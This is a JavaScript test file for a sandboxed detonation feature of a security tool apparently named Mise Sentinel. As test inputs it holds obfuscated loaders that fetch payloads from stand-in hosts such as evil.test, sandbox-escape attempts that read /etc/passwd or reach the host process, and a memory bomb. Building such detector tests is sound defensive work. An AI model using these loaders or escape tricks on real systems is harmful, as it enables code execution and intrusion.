// tests/sentinel-v2-detonation.test.js
// Verification for Mise Sentinel Phase V2-4: Sandboxed Dynamic Detonation & Gate G6 AST Self-Audit

'use strict';

const assert = require('node:assert/strict');
const fs = require('node:fs');
const path = require('node:path');
const { GUEST_CHANNELS } = require('../main/ipcGuard');
const { SENTINEL_CHANNELS } = require('../main/sentinel/ipc');
const { shouldAutoDetonate, detonatePayload } = require('../main/sentinel/detonation/index');
const { extractInlineScripts } = require('../main/sentinel/detonation/astEvaluator');

const ROOT = path.join(__dirname, '..');

function walkJsFiles(dir) {
    const results = [];
    const entries = fs.readdirSync(dir, { withFileTypes: true });
    for (let i = 0; i < entries.length; i += 1) {
        const full = path.join(dir, entries[i].name);
        if (entries[i].isDirectory()) {
            results.push(...walkJsFiles(full));
        } else if (entries[i].isFile() && entries[i].name.endsWith('.js')) {
            results.push(full);
        }
    }
    return results;
}

async function main() {
    // 1. Trigger policy: never auto-detonates clean downloads; runs on flagged obfuscated JS
    assert.equal(shouldAutoDetonate({ verdict: 'clean', format: 'js', findings: [], decodedLayers: [] }), false);
    assert.equal(shouldAutoDetonate({
        verdict: 'caution',
        format: 'js',
        findings: [{ ruleId: 'SENTINEL-JS-001', category: 'obfuscation', suppressed: false }],
        decodedLayers: []
    }), true);

    // 2. Runtime-concatenated loader evading static AST rules is caught dynamically
    const runtimeConcatLoader = [
        'const fn = "ev" + "al";',
        'const f = "fet" + "ch";',
        'const u = "https://" + "evil.test/" + "drop.js";',
        'globalThis[f](u);',
        'globalThis[fn]("document.write(\'<scr\' + \'ipt src=https://evil.test/x.js></scr\' + \'ipt>\');");'
    ].join('\n');

    const loaderRes = await detonatePayload(runtimeConcatLoader, { fileName: 'loader.js' });
    const loaderRules = new Set(loaderRes.findings.map((f) => f.ruleId));
    assert.equal(loaderRes.detonation.executed, true);
    assert.equal(loaderRes.detonation.timedOut, false);
    assert.ok(loaderRules.has('SENTINEL-DYN-001'), `Expected SENTINEL-DYN-001, got [${Array.from(loaderRules).join(', ')}]`);
    assert.ok(loaderRules.has('SENTINEL-DYN-002'), `Expected SENTINEL-DYN-002, got [${Array.from(loaderRules).join(', ')}]`);
    assert.ok(loaderRules.has('SENTINEL-DYN-003'), `Expected SENTINEL-DYN-003, got [${Array.from(loaderRules).join(', ')}]`);
    assert.ok(loaderRes.detonation.extractedUrls.some((u) => u.includes('https://evil.test/drop.js')));
    assert.ok(loaderRes.narrative && loaderRes.narrative.steps.length >= 2);

    // 3. Runtime WebAssembly instantiation triggers SENTINEL-DYN-004
    const wasmLoader = 'WebAssembly.instantiate(new Uint8Array([0x00, 0x61, 0x73, 0x6d]));';
    const wasmRes = await detonatePayload(wasmLoader, { fileName: 'wasm.js' });
    assert.ok(wasmRes.findings.some((f) => f.ruleId === 'SENTINEL-DYN-004'));

    // 4. Infinite-loop fuzz input terminates cleanly within 1.5 s hard cap
    const t0 = Date.now();
    const loopRes = await detonatePayload('while (true) {}', { fileName: 'loop.js', timeoutMs: 300 });
    const loopElapsed = Date.now() - t0;
    assert.equal(loopRes.detonation.executed, true);
    assert.equal(loopRes.detonation.timedOut, true);
    assert.ok(loopElapsed < 1500, `Infinite loop exceeded expected bound (${loopElapsed} ms)`);

    // 5. Memory bomb is contained by worker_threads resourceLimits without crashing host
    const memBomb = 'const a = []; while (true) { a.push(new Array(250000).fill("A")); }';
    const memRes = await detonatePayload(memBomb, { fileName: 'bomb.js', timeoutMs: 1500 });
    assert.equal(memRes.detonation.executed, true);
    assert.ok(memRes.detonation.memoryExceeded || memRes.detonation.timedOut || memRes.detonation.runtimeError);

    // 6. Negative host/prototype escape tests (including Error.prepareStackTrace)
    const escapeAttempts = [
        'try { process.exit(1); } catch (e) {}',
        'try { require("node:fs").readFileSync("/etc/passwd"); } catch (e) {}',
        'try { const F = this.constructor.constructor; F("return process")().exit(1); } catch (e) {}',
        'try { const F = fetch.constructor; F("return process")().exit(1); } catch (e) {}',
        'try { Object.prototype.pollutedBySandbox = 1; } catch (e) {}',
        'try { Error.prepareStackTrace = () => process; new Error().stack; } catch (e) {}'
    ].join('\n');
    const origPrepareStackTrace = Error.prepareStackTrace;
    const escRes = await detonatePayload(escapeAttempts, { fileName: 'escape.js' });
    assert.equal(escRes.detonation.executed, true);
    assert.equal(Object.prototype.pollutedBySandbox, undefined, 'Host Object.prototype must never be polluted');
    assert.equal(Error.prepareStackTrace, origPrepareStackTrace, 'Host Error.prepareStackTrace must never be mutated');

    // 7. Multi-layer obfuscation (String.fromCharCode + atob + loop decoder + eval) and HTML inline script extraction
    const b64Payload = Buffer.from('fetch("https://decoded.evil.test/stage2.sh");', 'utf8').toString('base64');
    const multiLayer = [
        `const b = "${b64Payload}";`,
        'const codes = [101, 118, 97, 108];',
        'let fn = "";',
        'for (let i = 0; i < codes.length; i += 1) { fn += String.fromCharCode(codes[i]); }',
        'globalThis[fn](atob(b));'
    ].join('\n');
    const multiRes = await detonatePayload(multiLayer, { fileName: 'multi.js' });
    const multiRules = new Set(multiRes.findings.map((f) => f.ruleId));
    assert.ok(multiRules.has('SENTINEL-DYN-001'), 'Expected SENTINEL-DYN-001 on multi-layer eval');
    assert.ok(multiRules.has('SENTINEL-DYN-002'), 'Expected SENTINEL-DYN-002 on decoded fetch');
    assert.ok(multiRes.detonation.extractedUrls.some((u) => u.includes('https://decoded.evil.test/stage2.sh')));

    const htmlPolyglot = '<html><body><script>const u = "https://html.test/a.js"; fetch(u);</script></body></html>';
    const htmlRes = await detonatePayload(htmlPolyglot, { fileName: 'dropper.html' });
    assert.ok(htmlRes.findings.some((f) => f.ruleId === 'SENTINEL-DYN-002'));
    assert.ok(htmlRes.detonation.extractedUrls.some((u) => u.includes('https://html.test/a.js')));

    // Non-standard HTML script closing tags must still be extracted and detonated
    assert.deepEqual(extractInlineScripts('<script>fetch("https://a.test/1.js");</script >'), ['fetch("https://a.test/1.js");']);
    assert.deepEqual(extractInlineScripts('<script>fetch("https://a.test/2.js");</script foo="bar">'), ['fetch("https://a.test/2.js");']);
    assert.deepEqual(extractInlineScripts('<SCRIPT>fetch("https://a.test/3.js");</SCRIPT\t\n bar>'), ['fetch("https://a.test/3.js");']);

    const malformedEndHtml = '<html><body><script>fetch("https://malformed-end.test/payload.js");</script foo="bar"></body></html>';
    const malformedEndRes = await detonatePayload(malformedEndHtml, { fileName: 'malformed.html' });
    assert.ok(malformedEndRes.findings.some((f) => f.ruleId === 'SENTINEL-DYN-002'));
    assert.ok(malformedEndRes.detonation.extractedUrls.some((u) => u.includes('https://malformed-end.test/payload.js')));

    // 8. Gate G6 AST self-audit: zero files in main/sentinel/ import node:vm, and detonation/ never uses eval/new Function
    const sentinelDir = path.join(ROOT, 'main', 'sentinel');
    const jsFiles = walkJsFiles(sentinelDir);
    const vmImporters = [];
    for (let i = 0; i < jsFiles.length; i += 1) {
        const src = fs.readFileSync(jsFiles[i], 'utf8');
        if (/\brequire\s*\(\s*['"](?:node:)?vm['"]\s*\)/.test(src)) {
            vmImporters.push(path.relative(ROOT, jsFiles[i]));
        }
    }
    assert.deepEqual(vmImporters, []);

    const detonationFiles = walkJsFiles(path.join(sentinelDir, 'detonation'));
    for (let i = 0; i < detonationFiles.length; i += 1) {
        const src = fs.readFileSync(detonationFiles[i], 'utf8');
        assert.equal(/\beval\s*\(/.test(src), false, `Unexpected host eval() in ${detonationFiles[i]}`);
        assert.equal(/\bnew\s+Function\s*\(/.test(src), false, `Unexpected host new Function() in ${detonationFiles[i]}`);
    }

    // 9. Host-only IPC & Security Console UI wiring
    assert.ok(SENTINEL_CHANNELS.includes('sentinel:detonate-text'));
    assert.equal(GUEST_CHANNELS.includes('sentinel:detonate-text'), false);
    const html = fs.readFileSync(path.join(ROOT, 'templates', 'security-console.html'), 'utf8');
    assert.ok(html.includes('id="SentinelDetonateBtn"'));
    assert.ok(html.includes('Inspect Dynamically (AST Sandbox)'));
    const consoleJs = fs.readFileSync(path.join(ROOT, 'modules', 'overlays', 'securityConsole.js'), 'utf8');
    assert.equal(consoleJs.includes('innerHTML'), false);
    assert.ok(consoleJs.includes('runDetonationFromUI'));

    console.log('✓ Mise Sentinel Phase V2-4 Sandboxed Dynamic Detonation & Gate G6 audit verified');
}

main().catch((err) => {
    console.error(err);
    process.exitCode = 1;
});
